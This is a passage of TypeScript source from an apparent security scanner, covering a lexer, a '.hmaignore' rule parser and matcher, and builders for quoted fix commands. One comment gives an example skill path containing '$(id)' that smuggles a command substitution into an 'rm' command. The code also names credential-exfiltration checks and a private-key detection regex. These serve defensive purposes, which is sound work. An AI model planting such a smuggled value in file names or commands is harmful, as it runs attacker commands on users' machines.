        // A line comment eats the rest of the line and carries nothing out.
        return DROP_CARRY;
      }
      if (next === '*') {
        inBlock = true;
        i += 2;
        continue;
      }
      if (slashMeaning === 'undecidable') {
        if (undecidableCount >= MAX_UNDECIDABLE_SLASHES) {
          // Past the budget: blank nothing further and drop the carry —
          // kept text over-reports at worst.
          return DROP_CARRY;
        }
        // Lex both ways; blank only what both lexings call template text,
        // and carry a state out only when both agree it is open.
        const regexBlank = new Uint8Array(line.length);
        const divisionBlank = new Uint8Array(line.length);
        const regexEnd = templateMaskInto(
          line, i, 'regex', false, [...parenStack], false, false, [...interpDepths], undecidableCount + 1, iters, regexBlank, limit,
        );
        const divisionEnd = templateMaskInto(
          line, i, 'division', false, [...parenStack], false, false, [...interpDepths], undecidableCount + 1, iters, divisionBlank, limit,
        );
        if (regexEnd === null || divisionEnd === null) return null;
        for (let k = i; k < line.length; k++) {
          const r = regexBlank[k];
          const d = divisionBlank[k];
          // Template text only where both lexings agree, and BLANK_HEAD
          // only where both wrote it before the earlier fixed step count.
          blank[k] = (r & d & 1) === 0 ? 0 : ((r | d) & 2) !== 0 ? BLANK_TAIL : BLANK_HEAD;
        }
        return {
          inTemplateLiteral: regexEnd.inTemplateLiteral && divisionEnd.inTemplateLiteral,
          inBlockComment: regexEnd.inBlockComment && divisionEnd.inBlockComment,
        };
      }
      if (slashMeaning === 'division') {
        i++;
        slashMeaning = 'regex';
        afterDot = false;
        continue;
      }
      // A regex literal's body is copied through verbatim: a backtick
      // inside it is regex text, not a template opener. Regex literals
      // cannot span lines, so an unterminated one carries nothing out.
      const end = scanRegexLiteralEnd(line, i);
      if (end === -1) return DROP_CARRY;
      iters += end - i;
      i = end;
      slashMeaning = 'division';
      afterDot = false;
      continue;
    }
    if (c === "'" || c === '"') {
      let j = i + 1;
      let closed = false;
      while (j < line.length) {
        if (++iters > limit) return null;
        if (iters > MAX_WALK_ITERATIONS) written = BLANK_TAIL;
        if (line[j] === '\\' && j + 1 < line.length) {
          j += 2;
          continue;
        }
        if (line[j] === c) {
          closed = true;
          break;
        }
        j++;
      }
      // An unclosed quote owns the rest of the line: nothing in it opens a
      // template, and this walker does not carry ordinary-string state.
      if (!closed) return DROP_CARRY;
      i = j + 1;
      slashMeaning = 'division';
      afterDot = false;
      continue;
    }
    if (c === '`') {
      blank[i] = written;
      inTemplate = true;
      i++;
      continue;
    }
    if (WORD_CHAR.test(c)) {
      const j = scanWordEnd(line, i);
      slashMeaning =
        !afterDot && REGEX_OPENING_KEYWORDS.has(line.slice(i, j)) ? 'regex' : 'division';
      iters += j - i;
      i = j;
      afterDot = false;
      continue;
    }
    if (c === '(') {
      parenStack.push(i);
      slashMeaning = 'regex';
      afterDot = false;
      i++;
      continue;
    }
    if (c === ')') {
      slashMeaning = slashMeaningAfterCloseParen(line, parenStack.pop());
      afterDot = false;
      i++;
      continue;
    }
    if (c === '{') {
      if (interpDepths.length > 0) interpDepths[interpDepths.length - 1]++;
      slashMeaning = 'regex';
      afterDot = false;
      i++;
      continue;
    }
    if (c === '}') {
      if (interpDepths.length > 0 && interpDepths[interpDepths.length - 1] === 0) {
        // The code-level `}` at depth zero: the interpolation closes and
        // the walk hands back to the enclosing template's text.
        blank[i] = written;
        interpDepths.pop();
        inTemplate = true;
        i++;
        continue;
      }
      if (interpDepths.length > 0) interpDepths[interpDepths.length - 1]--;
      slashMeaning = 'undecidable';
      afterDot = false;
      i++;
      continue;
    }
    if (c === ']') {
      slashMeaning = 'division';
      afterDot = false;
      i++;
      continue;
    }
    if (c === '.') {
      slashMeaning = 'division';
      afterDot = true;
      i++;
      continue;
    }
    if (c === ' ' || c === '\t' || c === '\r' || c === '\v' || c === '\f') {
      i++;
      continue;
    }
    slashMeaning = REGEX_OPENING_PUNCTUATORS.has(c) ? 'regex' : 'undecidable';
    afterDot = false;
    i++;
  }
  if (interpDepths.length > 0) {
    // End of line inside an interpolation (or a template nested in one):
    // an unsettled state. Drop the carry and read the next line as code —
    // over-reporting, never under-reporting.
    return DROP_CARRY;
  }
  // A path that passed the earlier fixed step count carries nothing out of
  // its line: the lines after it are read as code, as they were when the
  // walk stopped at that count.
  if (written === BLANK_TAIL) return DROP_CARRY;
  return { inTemplateLiteral: inTemplate, inBlockComment: inBlock };
}

/**
 * One parsed `.hmaignore` rule. Three channels, one file:
 *
 *   `<path>`                — scope: the path leaves the score and the exit code
 *   `<path>:<CHECK-ID>`     — scope, narrowed to one check on that path
 *   `!<CHECK-ID>`           — presentational: listed out, still scored and gated
 *
 * Every rule may carry a trailing `# <reason>` comment and an
 * `expires:<YYYY-MM-DD>` attribute at the end of the line. A
 * `<path>:<CHECK-ID>` rule REQUIRES the reason.
 */
export interface HmaIgnoreRule {
  /** 1-based line in the file. */
  line: number;
  /** The line as written. */
  rule: string;
  channel: 'hmaignore-path' | 'hmaignore-check' | 'hmaignore-path-check';
  /** Present for hmaignore-path and hmaignore-path-check. */
  path?: string;
  /** Present for hmaignore-check and hmaignore-path-check; UPPER-CASED pattern. */
  checkId?: string;
  /** Trailing `# <reason>` text, when non-empty. */
  reason?: string;
  /** YYYY-MM-DD as written. Only active rules parse into `rules`. */
  expires?: string;
}

export interface HmaIgnoreParseError {
  /** 1-based line; 0 for a file that exists and cannot be read. */
  line: number;
  /** The line as written ('' for the unreadable-file entry). */
  rule: string;
  error: string;
}

export interface ParsedHmaIgnore {
  /** True iff a `.hmaignore` exists at the target (readable or not). */
  present: boolean;
  /** '.hmaignore', relative to the target. */
  file: string;
  rules: HmaIgnoreRule[];
  /**
   * Every line the parser refused, one entry per line, loud and EXIT-NEUTRAL:
   * an unparseable, refused, lapsed or unreadable rule is inert, so everything
   * it would have hidden is already in the score and the exit code.
   */
  errors: HmaIgnoreParseError[];
}

/**
 * The two check-pattern expressions — one grammar
 * shared by `!<CHECK>` and `<path>:<CHECK>`. Matched case-insensitively;
 * matched ids are stored upper-cased, which is what the `secure` matcher has
 * always done at runtime.
 */
const CHECK_PATTERN_WITH_STAR = /^[A-Z0-9*]+(-[A-Z0-9*]+)*$/i;
const CHECK_PATTERN_EXACT = /^[A-Z][A-Z0-9]*(-[A-Z0-9]+)+$/i;

// The three channel spellings, written once. Every comparison below goes
// through these names (or `isScopeChannel`), never a string literal — a
// literal comparison is the pattern that let a fourth channel fall through
// the partition onto the wrong side of the gate.
const WHOLE_PATH_CHANNEL: HmaIgnoreRule['channel'] = 'hmaignore-path';
const PATH_CHECK_CHANNEL: HmaIgnoreRule['channel'] = 'hmaignore-path-check';
const CHECK_CHANNEL: HmaIgnoreRule['channel'] = 'hmaignore-check';

/** `2026-02-30` is not a date; neither is `2026-1-5` (zero-padded only). */
function isRealCalendarDate(value: string): boolean {
  if (!/^\d{4}-\d{2}-\d{2}$/.test(value)) return false;
  const [y, m, d] = value.split('-').map(Number);
  const dt = new Date(Date.UTC(y, m - 1, d));
  return dt.getUTCFullYear() === y && dt.getUTCMonth() === m - 1 && dt.getUTCDate() === d;
}

/**
 * The most UTF-16 code units of one `.hmaignore` field that an error message
 * or the `hmaignore` disclosure repeats. A longer line is still parsed and
 * applied in full; only its echo is cut, so a 4 MB line no longer makes a
 * report that carries it twice (as `rule` and again as `path`).
 */
export const HMAIGNORE_ECHO_MAX = 1024;

/** `text`, or its first HMAIGNORE_ECHO_MAX code units and its full length. */
function boundHmaIgnoreEcho(text: string): string {
  if (text.length <= HMAIGNORE_ECHO_MAX) return text;
  // Never end on the first half of a surrogate pair.
  const high = text.charCodeAt(HMAIGNORE_ECHO_MAX - 1);
  const cut = high >= 0xd800 && high <= 0xdbff ? HMAIGNORE_ECHO_MAX - 1 : HMAIGNORE_ECHO_MAX;
  return `${text.slice(0, cut)}… (${text.length} characters)`;
}

/**
 * The last whitespace-separated token of `text` and the index it starts at,
 * or null when `text` is blank. Scans from the end, so a long line costs time
 * linear in its length; `text.match(/(\S+)\s*$/)` retried the match at every
 * non-space character and took quadratic time on a long token.
 */
function lastHmaIgnoreToken(text: string): { token: string; start: number } | null {
  const isSpace = (c: string) => /\s/.test(c);
  let end = text.length;
  while (end > 0 && isSpace(text[end - 1])) end--;
  if (end === 0) return null;
  let start = end - 1;
  while (start > 0 && !isSpace(text[start - 1])) start--;
  return { token: text.slice(start, end), start };
}

/**
 * The two-step `.hmaignore` parser, steps (a)-(h).
 * `today` is the scan clock's UTC calendar date as `YYYY-MM-DD`, injected so
 * the row table in the tests is deterministic; a rule is active while
 * `today <= expires` (inclusive of the named day), and a lapsed rule is an
 * error entry, not a rule.
 */
export function parseHmaIgnore(content: string, today: string): { rules: HmaIgnoreRule[]; errors: HmaIgnoreParseError[] } {
  const rules: HmaIgnoreRule[] = [];
  const errors: HmaIgnoreParseError[] = [];
  const lines = content.split('\n');
  for (let i = 0; i < lines.length; i++) {
    const lineNo = i + 1;
    let raw = lines[i].replace(/\r$/, '');
    // (a) strip a leading BOM, trim, skip blanks and whole-line comments
    if (lineNo === 1 && raw.charCodeAt(0) === 0xfeff) raw = raw.slice(1);
    const asWritten = raw.trim();
    const fail = (error: string) => errors.push({ line: lineNo, rule: asWritten, error });
    if (asWritten.length === 0 || asWritten[0] === '#') continue;

    // (b) a `#` preceded by whitespace begins the trailing comment; the text
    // after it, trimmed, is the reason. `danger.py#1` is a path; `danger.py
    // # fixture` is a path with a reason.
    let text = asWritten;
    let reason = '';
    for (let j = 1; j < text.length; j++) {
      if (text[j] === '#' && (text[j - 1] === ' ' || text[j - 1] === '\t')) {
        reason = text.slice(j + 1).trim();
        text = text.slice(0, j).trimEnd();
        break;
      }
    }

    // (c) pull attributes from the END of what remains, repeatedly
    let expires: string | undefined;
    let attrError: string | undefined;
    for (;;) {
      const last = lastHmaIgnoreToken(text);
      if (!last || !/^expires:/i.test(last.token)) break;
      const token = last.token;
      if (expires !== undefined) {
        attrError = 'two `expires:` attributes on one line; keep one';
        break;
      }
      const value = token.slice('expires:'.length);
      if (!isRealCalendarDate(value)) {
        attrError = `\`${boundHmaIgnoreEcho(token)}\` is not a valid date; write \`expires:YYYY-MM-DD\``;
        break;
      }
      expires = value;
      text = text.slice(0, last.start).trimEnd();
    }
    if (attrError) { fail(attrError); continue; }
    if (/(^|\s)expires:/i.test(text)) {
      fail('`expires:` must follow the rule, at the end of the line');
      continue;
    }
    if (text.length === 0) {
      fail('an `expires:` attribute needs a rule in front of it');
      continue;
    }

    const attach = (rule: Omit<HmaIgnoreRule, 'line' | 'rule'>) => {
      // §2 — active while `today <= date` (ISO strings, so a laptop and a CI
      // runner agree at the same instant). From the next UTC day the line is
      // an error and its findings return to the report.
      if (expires !== undefined && today > expires) {
        fail(`expired on ${expires}; the rule is no longer applied and its findings are reported again`);
        return;
      }
      rules.push({ line: lineNo, rule: asWritten, ...rule });
    };

    // (d) `!<CHECK PATTERN>` — presentational check suppression
    if (text.startsWith('!')) {
      const pattern = text.slice(1);
      if (pattern.length === 0) { fail('empty check pattern; write `!<CHECK-ID>`'); continue; }
      const wellFormed = pattern.includes('*')
        ? CHECK_PATTERN_WITH_STAR.test(pattern)
        : CHECK_PATTERN_EXACT.test(pattern);
      if (!wellFormed) { fail(`\`${boundHmaIgnoreEcho(pattern)}\` is not a check pattern; write \`!<CHECK-ID>\` (for example \`!NEMO-009\`), or a path without the \`!\``); continue; }
      attach({
        channel: CHECK_CHANNEL,
        checkId: pattern.toUpperCase(),
        ...(reason ? { reason } : {}),
        ...(expires !== undefined ? { expires } : {}),
      });
      continue;
    }

    // (e) split at the LAST colon and classify the suffix
    const idx = text.lastIndexOf(':');
    let isPathCheck = false;
    let suffix = '';
    let prefix = text;
    let suffixError: string | undefined;
    if (idx >= 0) {
      suffix = text.slice(idx + 1);
      prefix = text.slice(0, idx);
      if (/[/\\.\s]/.test(suffix)) {
        // contains `/`, `\`, `.` or whitespace: not a check; the line is a path
      } else if (suffix.includes('*')) {
        if (/^[*-]+$/.test(suffix)) {
          suffixError = `\`<path>:*\` is not a form; write \`${boundHmaIgnoreEcho(prefix)}\` to exclude the whole path`;
        } else if (CHECK_PATTERN_WITH_STAR.test(suffix)) {
          isPathCheck = true;
        } else {
          suffixError = `\`${boundHmaIgnoreEcho(suffix)}\` is a malformed check pattern; use letters, digits, \`-\` and \`*\` only`;
        }
      } else if (CHECK_PATTERN_EXACT.test(suffix)) {
        isPathCheck = true;
      }
      // otherwise (`snapshot-10:30`): not letter-led-and-dashed, stays a path
    }
    if (suffixError) { fail(suffixError); continue; }

    if (isPathCheck) {
      // never a silent fallback to a path: each failed requirement is an error
      if (prefix.length === 0) { fail('empty path; write `<path>:<CHECK-ID>`'); continue; }
      if (prefix.includes('*')) { fail('globs are not supported in path rules; write a file or directory path (a directory covers everything under it)'); continue; }
      if (reason.length === 0) {
        fail('a `<path>:<CHECK-ID>` rule requires a reason; append `# <why>`');
        continue;
      }
      attach({
        channel: PATH_CHECK_CHANNEL,
        path: prefix,
        checkId: suffix.toUpperCase(),
        reason,
        ...(expires !== undefined ? { expires } : {}),
      });
      continue;
    }

    // (g) a path containing `*` is a loud error, never a silent no-op —
    // `*.py` and `dan*` matched nothing at all before this parser existed.
    // `[` is NOT a glob here (`app/[slug]/page.tsx` is a real path).
    if (text.includes('*')) { fail('globs are not supported in path rules; write a file or directory path (a directory covers everything under it)'); continue; }
    attach({
      channel: WHOLE_PATH_CHANNEL,
      path: text,
      ...(reason ? { reason } : {}),
      ...(expires !== undefined ? { expires } : {}),
    });
  }
  return { rules, errors };
}

/** The scan clock's UTC calendar date, the production value of `today` (h). */
export function utcToday(): string {
  return new Date().toISOString().slice(0, 10);
}

/**
 * Load and parse `.hmaignore` from a target directory. THE one parser —
 * `secure`, the post-NanoMind re-filter and `check` all read this. Exported
 * so the CLI can re-apply ignore filtering after NanoMind merge.
 *
 * A missing file is `present: false` and nothing else; a file that exists
 * and cannot be read is `present: true` with an `errors[]` entry at line 0
 * carrying the errno — loud, and exit-neutral like every other error here.
 */
export async function loadHmaIgnore(targetDir: string, today: string = utcToday()): Promise<ParsedHmaIgnore> {
  const ignorePath = path.join(targetDir, '.hmaignore');
  let content: string;
  try {
    content = await fs.readFile(ignorePath, 'utf-8');
  } catch (err) {
    const code = (err as NodeJS.ErrnoException)?.code;
    if (code === 'ENOENT') {
      return { present: false, file: '.hmaignore', rules: [], errors: [] };
    }
    return {
      present: true,
      file: '.hmaignore',
      rules: [],
      errors: [{ line: 0, rule: '', error: `cannot read .hmaignore (${code ?? 'unknown errno'})` }],
    };
  }
  return { present: true, file: '.hmaignore', ...parseHmaIgnore(content, today) };
}

/**
 * The `.hmaignore` a scan honours: the target's own file, or — when the
 * caller says the target is not the operator's (`readHmaIgnore: false`,
 * #455) — the record of a tree without one, so nothing the subject wrote can
 * narrow, suppress or disclose anything.
 */
async function loadOperatorHmaIgnore(targetDir: string, readHmaIgnore: boolean | undefined): Promise<ParsedHmaIgnore> {
  if (readHmaIgnore === false) return { present: false, file: '.hmaignore', rules: [], errors: [] };
  return loadHmaIgnore(targetDir);
}

/**
 * Check if a file path matches any .hmaignore path pattern. Exported so CLI
 * can filter findings after NanoMind merge.
 */
export function isPathIgnored(filePath: string, ignoredPaths: string[]): boolean {
  if (!filePath || ignoredPaths.length === 0) return false;
  const normalized = filePath.replace(/\\/g, '/');
  return ignoredPaths.some(pattern => {
    const normalizedPattern = pattern.replace(/\\/g, '/').replace(/\/$/, '');
    return normalized.startsWith(normalizedPattern + '/') || normalized === normalizedPattern;
  });
}

/**
 * THE check-pattern matcher — the one `secure` has always shipped, now the
 * only one: case-insensitive ids, `*` anywhere in the pattern.
 * `check` gains parity; the narrower trailing-`*`-only, case-sensitive
 * matcher that used to live beside it is deleted, because a grammar stricter
 * than its matcher would silently reopen the class this unit closes.
 *
 * A scan in order, not a regular expression: one `.*` per star backtracks
 * exponentially in the number of stars, the grammar accepts any number of
 * them, and so one `.hmaignore` line stalled `secure` and `check` for minutes
 * (#926). The text between stars is literal; the first piece is a prefix, the
 * last a suffix, and each piece between them is taken at its leftmost place
 * after the one before. A run of stars leaves empty pieces, which match
 * anywhere and are skipped.
 */
export function matchesCheckPattern(checkId: string, pattern: string): boolean {
  if (!checkId || !pattern) return false;
  const upper = checkId.toUpperCase();
  const compiled = compileCheckPattern(pattern);
  if (compiled.literal !== undefined) return upper === compiled.literal;

  const pieces = compiled.pieces;
  const first = pieces[0];
  const last = pieces[pieces.length - 1];
  if (upper.length < first.length + last.length) return false;
  if (!upper.startsWith(first) || !upper.endsWith(last)) return false;
  const end = upper.length - last.length;
  let pos = first.length;
  for (let i = 1; i < pieces.length - 1; i++) {
    const piece = pieces[i];
    if (piece.length === 0) continue;
    const at = upper.indexOf(piece, pos);
    if (at < 0 || at + piece.length > end) return false;
    pos = at + piece.length;
  }
  return true;
}

/**
 * A check pattern upper-cased and split at its stars, once. A finding is
 * matched against every rule's pattern, so doing this per call made a scan
 * with many findings pay for a multi-megabyte `.hmaignore` line once per
 * finding. The cache is bounded; a scan holds few distinct patterns.
 */
interface CompiledCheckPattern {
  /** The upper-cased pattern when it has no star; otherwise undefined. */
  literal?: string;
  pieces: string[];
}
const COMPILED_CHECK_PATTERNS = new Map<string, CompiledCheckPattern>();
const COMPILED_CHECK_PATTERNS_MAX = 512;

function compileCheckPattern(pattern: string): CompiledCheckPattern {
  const cached = COMPILED_CHECK_PATTERNS.get(pattern);
  if (cached) return cached;
  const p = pattern.toUpperCase();
  const compiled: CompiledCheckPattern = p.includes('*')
    ? { pieces: p.split('*') }
    : { literal: p, pieces: [] };
  if (COMPILED_CHECK_PATTERNS.size >= COMPILED_CHECK_PATTERNS_MAX) COMPILED_CHECK_PATTERNS.clear();
  COMPILED_CHECK_PATTERNS.set(pattern, compiled);
  return compiled;
}

/**
 * Every path a finding speaks for — `details.files` plus `file` (#280).
 * Module-level so `secure`'s scan pass, the post-merge re-filter and the
 * `check` arm apply one rulebook.
 */
export function coveredFilesOfFinding(f: { file?: string; details?: Record<string, unknown> }): string[] {
  const listed = Array.isArray(f.details?.files) ? (f.details.files as unknown[]) : [];
  return [...new Set(
    [f.file, ...listed].filter(
      (p): p is string => typeof p === 'string' && p.length > 0,
    ),
  )];
}

/**
 * #280 — decide whether a set of ignored paths suppresses a finding, keying
 * on ALL the paths it covers. Returns true to KEEP; may re-point `f.file` /
 * `f.details.files` onto surviving paths in place. See the method of the
 * same name on `HardeningScanner` for the full history; the logic moved to
 * module level so the `<path>:<CHECK>` tier and the `check` command share it.
 */
export function retainAfterPathSuppression(
  f: { checkId: string; file?: string; details?: Record<string, unknown> },
  ignoredPaths: string[],
): boolean {
  // A coverage statement is not a finding ABOUT a path's contents, so a path
  // rule cannot scope it away (#438).
  if (f.checkId === 'SCAN-UNREAD-001') return true;

  const covered = coveredFilesOfFinding(f);
  // Nothing path-shaped to judge — a finding about the tree as a whole.
  if (covered.length === 0) return true;

  const survivors = covered.filter((p) => !isPathIgnored(p, ignoredPaths));
  if (survivors.length === 0) return false;
  if (survivors.length === covered.length) return true;

  // Partially ignored: keep it, but stop naming suppressed paths.
  if (f.file && isPathIgnored(f.file, ignoredPaths)) {
    f.file = survivors[0];
  }
  if (Array.isArray(f.details?.files)) {
    (f.details as { files: string[] }).files = survivors;
  }
  return true;
}

/** What `matchHmaIgnore` decided for one finding. */
export interface HmaIgnoreMatch {
  channel: 'hmaignore-path' | 'hmaignore-check' | 'hmaignore-path-check';
  /**
   * 1-based line of the attributed rule — the first matching rule in file
   * order WITHIN the winning tier. Undefined when a programmatic ignore path
   * (no `.hmaignore` line) did the covering.
   */
  line?: number;
}

/**
 * Classify one finding against a parsed `.hmaignore` — the one place the
 * three channels' precedence lives. Tiers, in order:
 * whole-path, then `<path>:<CHECK>`, then `!<CHECK>`. A flat first-in-file-
 * order walk would let a `!NEMO-009` on line 1 keep a `danger.py:NEMO-009`
 * finding in the exit code, inverting the scope semantics.
 *
 * May re-point a partially-covered multi-file finding in place (#280).
 * Returns null when no rule matches (the finding stays reported).
 */
export function matchHmaIgnore(
  f: { checkId: string; file?: string; details?: Record<string, unknown> },
  parsed: ParsedHmaIgnore,
  additionalIgnorePaths: string[] = [],
): HmaIgnoreMatch | null {
  const wholePathRules = parsed.rules.filter((r) => r.channel === WHOLE_PATH_CHANNEL);
  const allPaths = [...wholePathRules.map((r) => r.path as string), ...additionalIgnorePaths];

  // Tier 1: whole-path. Suppresses only when EVERY covered path is ignored;
  // otherwise keeps the finding, re-pointed off the ignored paths.
  if (allPaths.length > 0 && !retainAfterPathSuppression(f, allPaths)) {
    const attributed =
      wholePathRules.find((r) => f.file && isPathIgnored(f.file, [r.path as string]))
      ?? wholePathRules.find((r) => coveredFilesOfFinding(f).some((p) => isPathIgnored(p, [r.path as string])));
    return { channel: WHOLE_PATH_CHANNEL, line: attributed?.line };
  }

  // Tier 2: `<path>:<CHECK>` — scope, narrowed to one check. Same whole-set
  // rule as tier 1, over the paths of the rules whose pattern matches this
  // check; the same SCAN-UNREAD-001 carve-out (a path rule cannot make an
  // unread file read, and neither can a narrower one).
  if (f.checkId !== 'SCAN-UNREAD-001') {
    const pcRules = parsed.rules.filter(
      (r) => r.channel === PATH_CHECK_CHANNEL && matchesCheckPattern(f.checkId, r.checkId as string),
    );
    if (pcRules.length > 0) {
      const covered = coveredFilesOfFinding(f);
      const pcPaths = pcRules.map((r) => r.path as string);
      if (covered.length > 0 && covered.every((p) => isPathIgnored(p, pcPaths))) {
        const attributed =
          pcRules.find((r) => f.file && isPathIgnored(f.file, [r.path as string])) ?? pcRules[0];
        return { channel: PATH_CHECK_CHANNEL, line: attributed.line };
      }
    }
  }

  // Tier 3: `!<CHECK>` — presentational.
  const checkRule = parsed.rules.find(
    (r) => r.channel === CHECK_CHANNEL && matchesCheckPattern(f.checkId, r.checkId as string),
  );
  if (checkRule) return { channel: CHECK_CHANNEL, line: checkRule.line };

  return null;
}

/**
 * #1033 — the `.hmaignore` rule that forbids a `--fix` write, or undefined
 * when none does. A scope rule takes a path out of the scan, so a fix for a
 * finding the report never shows has no business rewriting that path:
 * `secure --fix` rewrote `fixtures/config.json` under a `fixtures/` rule.
 *
 * `relPaths` are every target-relative spelling the write can be known by
 * (the path as requested and the destination it resolves to), so a link from
 * an in-scope name into an excluded directory is refused like the file
 * itself. `checkIds` are the checks whose fix the written content carries; a
 * `<path>:<CHECK>` rule refuses the write when its pattern matches any of
 * them. A `!<CHECK>` rule is presentational and never refuses a write.
 * Whole-path rules are consulted first, matching `matchHmaIgnore`'s tiers.
 */
export function hmaIgnoreRuleExcludingFixWrite(
  relPaths: readonly string[],
  checkIds: readonly string[],
  parsed: Pick<ParsedHmaIgnore, 'rules'> | undefined,
): HmaIgnoreRule | undefined {
  if (!parsed || parsed.rules.length === 0) return undefined;
  const paths = relPaths.filter((p) => p.length > 0);
  const covers = (r: HmaIgnoreRule) => paths.some((p) => isPathIgnored(p, [r.path as string]));
  return parsed.rules.find((r) => r.channel === WHOLE_PATH_CHANNEL && covers(r))
    ?? parsed.rules.find(
      (r) => r.channel === PATH_CHECK_CHANNEL
        && checkIds.some((id) => matchesCheckPattern(id, r.checkId as string))
        && covers(r),
    );
}

/**
 * Project a parsed file plus per-line match counts into the disclosure the
 * CLI carries. `matchedByLine` must be counted over EXACTLY the
 * findings the `suppressed`/`outOfScope` Rows count — that identity is the
 * Σ-matched cross-check in the tests. A `<path>:<CHECK>` rule absorbed by a
 * whole-path rule carries `redundantTo` (and, the tiers being what they are,
 * `matched: 0`) — reported redundant, never silently swallowed.
 */
/**
 * Per-rule match counts for the `.hmaignore` disclosure, and the findings
 * behind them (#465): identity plus the cited file, never message or evidence.
 *
 * Shared by the scan pass and `reapplyIgnoreFilters`, which count over
 * different arrays through their own gates; `include` is that gate, so Σ
 * matched per rule stays equal to the Row counts each site discloses.
 */
export function tallyHmaIgnoreMatches<T extends SecurityFindingDraft>(
  findings: Iterable<T>,
  attribution: ReadonlyMap<T, number>,
  include: (f: T) => boolean,
): {
  matchedByLine: Map<number, number>;
  excludedByLine: Map<number, Array<{ checkId: string; severity: string; file?: string }>>;
} {
  const matchedByLine = new Map<number, number>();
  const excludedByLine = new Map<number, Array<{ checkId: string; severity: string; file?: string }>>();
  for (const f of findings) {
    if (!include(f)) continue;
    const line = attribution.get(f);
    if (line === undefined) continue;
    matchedByLine.set(line, (matchedByLine.get(line) ?? 0) + 1);
    const excluded = excludedByLine.get(line) ?? [];
    // `|| 'info'`, as `summarizeSuppressed` does, so the two records agree.
    excluded.push({ checkId: f.checkId, severity: f.severity || 'info', ...(f.file ? { file: f.file } : {}) });
    excludedByLine.set(line, excluded);
  }
  return { matchedByLine, excludedByLine };
}

export function buildHmaIgnoreDisclosure(
  parsed: ParsedHmaIgnore,
  matchedByLine: ReadonlyMap<number, number>,
  excludedByLine: ReadonlyMap<number, ReadonlyArray<{ checkId: string; severity: string; file?: string }>> = new Map(),
): HmaIgnoreDisclosure | undefined {
  if (!parsed.present) return undefined;
  const wholePathRules = parsed.rules.filter((r) => r.channel === WHOLE_PATH_CHANNEL);
  return {
    file: parsed.file,
    rules: parsed.rules.map((r) => {
      const absorbedBy = r.channel === PATH_CHECK_CHANNEL
        ? wholePathRules.find((wp) => isPathIgnored(r.path as string, [wp.path as string]))
        : undefined;
      // Every field taken from the line's own text is echoed bounded; the
      // rule itself was matched above and during the scan in full.
      return {
        line: r.line,
        rule: boundHmaIgnoreEcho(r.rule),
        channel: r.channel,
        ...(r.path !== undefined ? { path: boundHmaIgnoreEcho(r.path) } : {}),
        ...(r.checkId !== undefined ? { checkId: boundHmaIgnoreEcho(r.checkId) } : {}),
        ...(r.reason !== undefined ? { reason: boundHmaIgnoreEcho(r.reason) } : {}),
        ...(r.expires !== undefined ? { expires: r.expires } : {}),
        matched: matchedByLine.get(r.line) ?? 0,
        ...(excludedByLine.get(r.line)?.length ? { excluded: [...excludedByLine.get(r.line)!] } : {}),
        ...(absorbedBy ? { redundantTo: absorbedBy.line } : {}),
      };
    }),
    errors: parsed.errors.map((e) => ({ line: e.line, rule: boundHmaIgnoreEcho(e.rule), error: e.error })),
  };
}

const MAX_FILE_SIZE = 10 * 1024 * 1024; // 10MB max file size to prevent memory exhaustion
const MAX_LINE_LENGTH = 10000; // 10KB max line length for regex safety

/** Read cap for a `.json` key-file candidate (#577). */
const MAX_KEY_JSON_BYTES = 256 * 1024;
/** Read cap for locating a key file's PEM header; the cap `pemLooksPrivate` reads to. */
const MAX_KEY_PEM_BYTES = 5 * 1024 * 1024;
/** A PEM private-key header line: PKCS#1, PKCS#8, EC, OpenSSH, PGP and the encrypted forms. */
const PEM_PRIVATE_KEY_HEADER = /-----BEGIN [A-Z0-9 ]*PRIVATE KEY[A-Z ]*-----/;

/**
 * Walk depth for the shell-script checks (INSTALL-001, SHELL-EXFIL-001,
 * DOCKERINJ-001).
 *
 * These walked with `maxDepth 2`, which stops one directory short of where
 * skill scripts live: `skills/foo/scripts/setup.sh` is depth 3 from the repo
 * root, so a credential upload sitting in a bundled installer was never read.
 * 5 matches the depth the same walker is already given for the shell/JS/Python/
 * YAML sweep at `checkNemoClawPatterns`, so this is the file's existing bound
 * rather than a new one.
 */
const SHELL_CHECK_MAX_DEPTH = 5;

/** Interpreters whose scripts the shell-script checks read. */
const SHELL_INTERPRETERS = new Set(['sh', 'bash', 'zsh', 'dash', 'ksh', 'mksh', 'ash']);

/**
 * True when `head` begins with a shebang naming a shell: `#!/bin/sh`,
 * `#! /usr/bin/bash -e`, `#!/usr/bin/env zsh`, `#!/usr/bin/env -S bash -eu`.
 * Only the first line is considered, as `execve` does.
 */
export function isShellShebang(head: string): boolean {
  if (!head.startsWith('#!')) return false;
  const firstLine = head.slice(2).split(/\r?\n/, 1)[0];
  const words = firstLine.trim().split(/\s+/).filter(Boolean);
  if (words.length === 0) return false;
  let interpreter = path.posix.basename(words[0]);
  if (interpreter === 'env') {
    // `env [-S] [-i] [NAME=value …] program`: the first word that is neither
    // an option nor an assignment is the program.
    const program = words.slice(1).find(w => !w.startsWith('-') && !/^[A-Za-z_][A-Za-z0-9_]*=/.test(w));
    if (!program) return false;
    interpreter = path.posix.basename(program);
  }
  return SHELL_INTERPRETERS.has(interpreter);
}

/**
 * Shell-escape a string for safe interpolation into advisory fix commands.
 *
 * #328 — an alias for the one implementation in `src/ui/shell-quote.ts`. Two
 * copies of this function lived in this file under two names, which is how the
 * report that most needed it ended up with neither.
 */
const shellEscape = shellQuote;

/**
 * `rm <path>` for a file this scanner wants removed, quoted (#273).
 *
 * These `fix:` strings are DATA — built here, rendered from `src/cli.ts` much
 * later as `f.fix` — so the source gate, which follows taint one level inside a
 * single file, never saw them. Unquoted, a skill at `.claude/skills/my
 * skill$(id)/SKILL.md` produced `rm .claude/skills/my skill$(id)/SKILL.md`:
 * three arguments, one of them a live command substitution, on a command whose
 * whole job is deletion.
 *
 * When the path cannot be shown truthfully there is no command, per the rule in
 * `shell-quote.ts`: the finding already names the file in its `file` field, and
 * a `rm` naming bytes the reader cannot see deletes the wrong thing. The prose
 * says what to do and why no command came with it.
 */
/**
 * `chmod 600 <files…>` with every operand quoted (#273).
 *
 * A list, so it fails as a list: if any one name cannot be shown truthfully the
 * whole command is withheld, because a `chmod` that silently drops one file
 * reports a remedy it did not offer. The names stay on the finding's
 * `details.files`, which is where the reader gets them.
 */
function chmodFix(files: readonly string[]): string {
  const cited = citationPaths(files);
  return cited === null
    ? 'Set these files to mode 600. At least one name cannot be shown truthfully in a shell command, so no runnable citation is offered — the full list is on this finding.'
    : `chmod 600 ${cited}`;
}

function removeFileFix(relativePath: string, why: string): string {
  return commandNaming(relativePath, (p) => `rm ${p}`)
